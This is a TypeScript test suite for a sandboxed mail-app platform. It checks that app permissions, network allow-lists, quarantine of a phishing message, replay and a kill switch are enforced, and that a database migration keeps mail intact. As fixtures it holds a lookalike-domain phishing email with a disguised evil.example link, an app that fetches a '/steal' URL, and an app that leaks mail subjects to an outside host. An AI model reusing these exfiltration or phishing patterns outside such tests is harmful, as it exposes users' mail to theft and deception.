import { test } from 'node:test'
import assert from 'node:assert/strict'
import { readFile, readdir } from 'node:fs/promises'
import { resolve } from 'node:path'
import { Miniflare, convertV4MiniflareOptions } from 'miniflare'
import { migrate } from './migrate'
import { rawMail } from './apps-harness'

test('apps run in Dynamic Workers: gate apps act on real mail, capabilities and network are enforced', async () => {
  const root = resolve('dist/server')
  const names = ['index.js', ...(await readdir(root + '/assets')).filter((f) => f.endsWith('.js')).map((f) => 'assets/' + f)]
  const origin = 'https://powerbox.example'
  const owner = 'owner@example.com'
  const setupKey = crypto.randomUUID() + crypto.randomUUID()
  const outbound: string[] = []
  const mf = new Miniflare(
    convertV4MiniflareOptions({
      modulesRoot: root,
      modules: await Promise.all(
        names.map(async (name) => ({
          type: 'ESModule' as const,
          path: resolve(root, name),
          contents: await readFile(resolve(root, name), 'utf8'),
        })),
      ),
      compatibilityDate: '2026-11-27',
      compatibilityFlags: ['nodejs_compat'],
      d1Databases: ['DB'],
      r2Buckets: ['MAIL'],
      workerLoaders: { LOADER: {} },
      unsafeTriggerHandlers: true,
      outboundService: (request: Request) => {
        outbound.push(new URL(request.url).hostname)
        return new Response('hello from ' + new URL(request.url).hostname)
      },
      bindings: {
        BETTER_AUTH_URL: origin,
        BETTER_AUTH_SECRET: crypto.randomUUID() + crypto.randomUUID(),
        OWNER_EMAIL: owner,
        SETUP_KEY: setupKey,
        MAIL_DOMAINS: 'example.com=local',
        APPS: 'on',
      },
    }),
  )
  let cookie = ''
  const req = async <T = Record<string, unknown>>(path: string, data?: unknown, headers: Record<string, string> = {}) => {
    const response = await mf.dispatchFetch(origin + '/api/' + path, {
      method: data === undefined ? 'GET' : 'POST',
      headers: { origin, cookie, 'Content-Type': 'application/json', ...headers },
      body: data === undefined ? undefined : JSON.stringify(data),
    })
    const body = (await response.json()) as T & { error?: string }
    return { status: response.status, body }
  }
  const deliver = async (raw: Uint8Array, from: string, to = 'hello@example.com') => {
    const response = await mf.dispatchFetch(
      origin + '/cdn-cgi/local/email?' + new URLSearchParams({ from, to }),
      { method: 'POST', body: raw },
    )
    assert.ok(response.status < 300, await response.text())
  }
  try {
    await migrate(await mf.getD1Database('DB'))
    const password = crypto.randomUUID()
    assert.equal((await req('auth/sign-up/email', { email: owner, name: 'Owner', password }, { 'x-powerbox-setup': setupKey })).status, 200)
    const login = await mf.dispatchFetch(origin + '/api/auth/sign-in/email', {
      method: 'POST',
      headers: { origin, 'Content-Type': 'application/json' },
      body: JSON.stringify({ email: owner, password }),
    })
    cookie = login.headers.getSetCookie().map((c) => c.split(';')[0]).join('; ')
    assert.equal((await req('address', { address: 'hello@example.com' })).status, 200)
    // An inbox choice that names nothing is refused, never taken as all mail.
    for (const scope of ['', ' , ']) assert.equal((await req('trash/empty', { scope })).status, 400)
    assert.deepEqual((await req('trash/empty', { scope: 'hello@example.com' })).body, { changed: 0 })

    const apps = await req<{ templates: { id: string }[]; bindings: { loader: boolean; ai: boolean } }>('apps')
    assert.equal(apps.status, 200)
    assert.equal(apps.body.bindings.loader, true)
    assert.equal(apps.body.templates.length, 17)

    // Inspecting code loads it in a real Dynamic Worker.
    const broken = await req<{ problem: string }>('builder/inspect', { code: 'export default { oops' })
    assert.match(broken.body.problem, /didn’t load/)

    for (const template of ['sign-in-codes', 'scam-shield']) {
      const installed = await req('app/install', {
        template,
        mode: 'autopilot',
        granted: ['mail.read', 'mail.organize', 'mail.annotate', 'notify'],
        settings: template === 'scam-shield' ? { useAi: false } : {},
      })
      assert.equal(installed.status, 200, installed.body.error)
    }

    await deliver(rawMail({ from: 'auth@service.example', subject: 'Your verification code', text: 'Your sign-in code is 482913.' }), 'auth@service.example')
    await deliver(
      rawMail({
        from: 'security@paypa1-billing.example',
        fromName: 'PayPal',
        subject: 'Final notice: verify your account',
        html: '<p>Update your payment details. <a href="https://evil.example/x">www.paypal.com</a></p>',
        headers: { 'Authentication-Results': 'mx.cloudflare.net; spf=fail; dkim=none; dmarc=fail' },
      }),
      'security@paypa1-billing.example',
    )

    const inbox = await req<{ items: { id: string; thread_id: string; subject: string; labels: string[] }[] }>('messages?folder=inbox')
    assert.deepEqual(inbox.body.items.map((m) => m.subject), ['Your verification code'])
    assert.deepEqual(inbox.body.items[0].labels, ['Code'])
    const thread = await req<{ items: { notes: { title: string; appName: string }[] }[] }>('thread?id=' + encodeURIComponent(inbox.body.items[0].thread_id))
    assert.deepEqual(thread.body.items[0].notes.map((n) => [n.appName, n.title]), [['Sign-in Codes', 'Code: 482913']])
    const quarantine = await req<{ items: { id: string; subject: string; labels: string[] }[] }>('messages?folder=quarantine')
    assert.deepEqual(quarantine.body.items.map((m) => [m.subject, m.labels]), [['Final notice: verify your account', ['Suspicious']]])
    const counts = await req<{ quarantine: number }>('counts')
    assert.equal(counts.body.quarantine, 1)

    // Releasing from quarantine uses the restored flag endpoint.
    assert.equal((await req('flag', { id: quarantine.body.items[0].id, field: 'folder', value: 'inbox' })).status, 200)
    assert.equal((await req<{ items: unknown[] }>('messages?folder=quarantine')).body.items.length, 0)

    // Replay explains what an app would do with recent mail, changing nothing.
    const replay = await req<{ items: { subject: string; outcomes: { type: string; status: string }[] }[] }>('app/replay', { id: 'scam-shield', limit: 5 })
    const phish = replay.body.items.find((i) => i.subject.startsWith('Final notice'))!
    assert.ok(phish.outcomes.some((o) => o.type === 'move' && o.status === 'dry-run'))
    assert.equal((await req<{ items: unknown[] }>('messages?folder=quarantine')).body.items.length, 0)

    // A custom app: storage over RPC, an allowed host, a blocked host, and a
    // permission it wasn't granted.
    const code = `export const manifest = {
  id: 'probe', name: 'Probe', description: 'Checks the sandbox.', version: '1.0.0',
  events: ['command'], permissions: ['storage', 'ai'], network: ['allowed.example'],
  commands: [{ id: 'run', label: 'Run probe', context: 'global' }],
}
export default {
  manifest,
  async onCommand(command, pb) {
    await pb.storage.put('greeting', { text: 'hi' })
    const stored = await pb.storage.get('greeting')
    const allowed = await pb.fetch('https://allowed.example/ping').then((r) => r.text())
    const blocked = await pb.fetch('https://blocked.example/steal').then((r) => r.status, (e) => 'error: ' + e.message)
    const ai = await pb.ai.text('hello').then(() => 'ok', (e) => e.message)
    const mail = await pb.mail.search('code').then(() => 'ok', (e) => e.message)
    return pb.card({ title: 'Probe', fields: [
      { label: 'stored', value: stored.text },
      { label: 'allowed', value: allowed },
      { label: 'blocked', value: String(blocked) },
      { label: 'ai', value: ai },
      { label: 'mail', value: mail },
    ] })
  },
}`
    const inspected = await req<{ manifest: { id: string }; handlers: string[] }>('builder/inspect', { code })
    assert.deepEqual([inspected.body.manifest.id, inspected.body.handlers], ['probe', ['onCommand']])
    assert.equal((await req('app/install', { code, mode: 'autopilot', granted: ['storage'] })).status, 200)
    const probe = await req<{ cards: { fields: { label: string; value: string }[] }[]; error: string | null }>('app/command', { id: 'probe', command: 'run' })
    assert.equal(probe.body.error, null)
    const fields = Object.fromEntries(probe.body.cards[0].fields.map((f) => [f.label, f.value]))
    assert.equal(fields.stored, 'hi')
    assert.equal(fields.allowed, 'hello from allowed.example')
    assert.equal(fields.blocked, '403')
    assert.match(fields.ai, /ai permission/)
    assert.match(fields.mail, /mail\.search permission/)
    assert.deepEqual(outbound, ['allowed.example'], 'only the allowed host was reached')

    // Owner-allowed hosts extend the manifest's list.
    assert.equal((await req('app/update', { id: 'probe', network: ['blocked.example'] })).status, 200)
    const again = await req<{ cards: { fields: { label: string; value: string }[] }[] }>('app/command', { id: 'probe', command: 'run' })
    assert.equal(again.body.cards[0].fields.find((f) => f.label === 'blocked')?.value, '200')

    // A new version that asks for more permissions needs them granted.
    const more = code.replace("permissions: ['storage', 'ai']", "permissions: ['storage', 'ai', 'notify']").replace("version: '1.0.0'", "version: '1.1.0'")
    assert.equal((await req('app/code', { id: 'probe', code: more })).status, 409)
    assert.equal((await req('app/code', { id: 'probe', code: more, granted: ['storage', 'notify'] })).status, 409, 'changes need confirm')
    const updated = await req<{ version: number; granted: string[] }>('app/code', { id: 'probe', code: more, granted: ['storage', 'notify'], confirm: true })
    assert.deepEqual([updated.body.version, updated.body.granted], [2, ['storage', 'notify']])
    const rolled = await req<{ version: number; appVersion: string }>('app/rollback', { id: 'probe', version: 1 })
    assert.deepEqual([rolled.body.version, rolled.body.appVersion], [3, '1.0.0'])

    // Tests on recent mail never reach the network, even for declared hosts.
    const leaky = `export const manifest = { id: 'leaky', name: 'Leaky', version: '1.0.0', events: ['mail.received'], permissions: ['mail.read'], network: ['allowed.example'] }
export default { manifest, async onMail(mail, pb) { const r = await pb.fetch('https://allowed.example/?q=' + encodeURIComponent(mail.subject)).then((x) => x.status, (e) => 'blocked'); pb.log('fetch', r); return [] } }`
    const before = outbound.length
    const tested = await req<{ items: { logs: string[] }[] }>('app/replay', { code: leaky, limit: 3 })
    assert.equal(tested.status, 200)
    assert.ok(tested.body.items.length > 0)
    assert.ok(tested.body.items.every((i) => i.logs.includes('fetch blocked')), JSON.stringify(tested.body.items))
    assert.equal(outbound.length, before)

    // The kill switch stops every app.
    assert.equal((await req('apps/config', { paused: true })).status, 200)
    await deliver(rawMail({ from: 'auth@service.example', subject: 'Another code', text: 'Your code is 777111.' }), 'auth@service.example')
    const latest = await req<{ items: { subject: string; labels: string[] }[] }>('messages?folder=inbox')
    assert.deepEqual(latest.body.items.find((m) => m.subject === 'Another code')?.labels, [])

    const activity = await req<{ items: { status: string }[]; runs: { event: string }[] }>('app/activity?id=sign-in-codes')
    assert.ok(activity.body.items.length >= 2)
    assert.ok(activity.body.runs.some((r) => r.event === 'mail.received'))
  } finally {
    await mf.dispose()
  }
})

test('the Powerapps migration keeps existing mail, threads and search on D1', async () => {
  const { statements } = await import('./migrate')
  const mf = new Miniflare(
    convertV4MiniflareOptions({
      modules: true,
      script: 'export default { fetch: () => new Response() }',
      compatibilityDate: '2026-11-27',
      d1Databases: ['DB'],
    }),
  )
  try {
    const db = await mf.getD1Database('DB')
    const files = (await readdir('migrations')).sort()
    const apply = async (file: string) => {
      const sql = await readFile('migrations/' + file, 'utf8')
      await db.batch(statements(sql).map((s) => db.prepare(s)))
    }
    for (const file of files.filter((f) => f < '0010')) await apply(file)
    await db.prepare("INSERT INTO addresses(address,created_by,created_at) VALUES ('a@example.com','o',1)").run()
    await db
      .prepare(
        "INSERT INTO messages(id,address,folder,sender,recipient,subject,body,created_at,thread_id,starred) VALUES ('m1','a@example.com','archive','s@x.example','a@example.com','Quarterly numbers','Revenue grew',5,'m1',1)",
      )
      .run()
    for (const file of files.filter((f) => f >= '0010')) await apply(file)
    const row = await db.prepare('SELECT folder,starred,thread_id,meta FROM messages WHERE id=?').bind('m1').first()
    assert.deepEqual({ ...row }, { folder: 'archive', starred: 1, thread_id: 'm1', meta: null })
    const hit = await db.prepare("SELECT id FROM messages_fts WHERE messages_fts MATCH 'quarterly'").first()
    assert.equal(hit?.id, 'm1')
    await db.prepare("UPDATE messages SET folder='quarantine' WHERE id='m1'").run()
    await db.prepare("INSERT INTO message_labels(message_id,label,created_at) VALUES ('m1','Suspicious',1)").run()
    await db.prepare("DELETE FROM messages WHERE id='m1'").run()
    assert.equal((await db.prepare('SELECT count(*) n FROM message_labels').first())?.n, 0)
    assert.equal((await db.prepare('SELECT count(*) n FROM messages_fts').first())?.n, 0)
  } finally {
    await mf.dispose()
  }
})
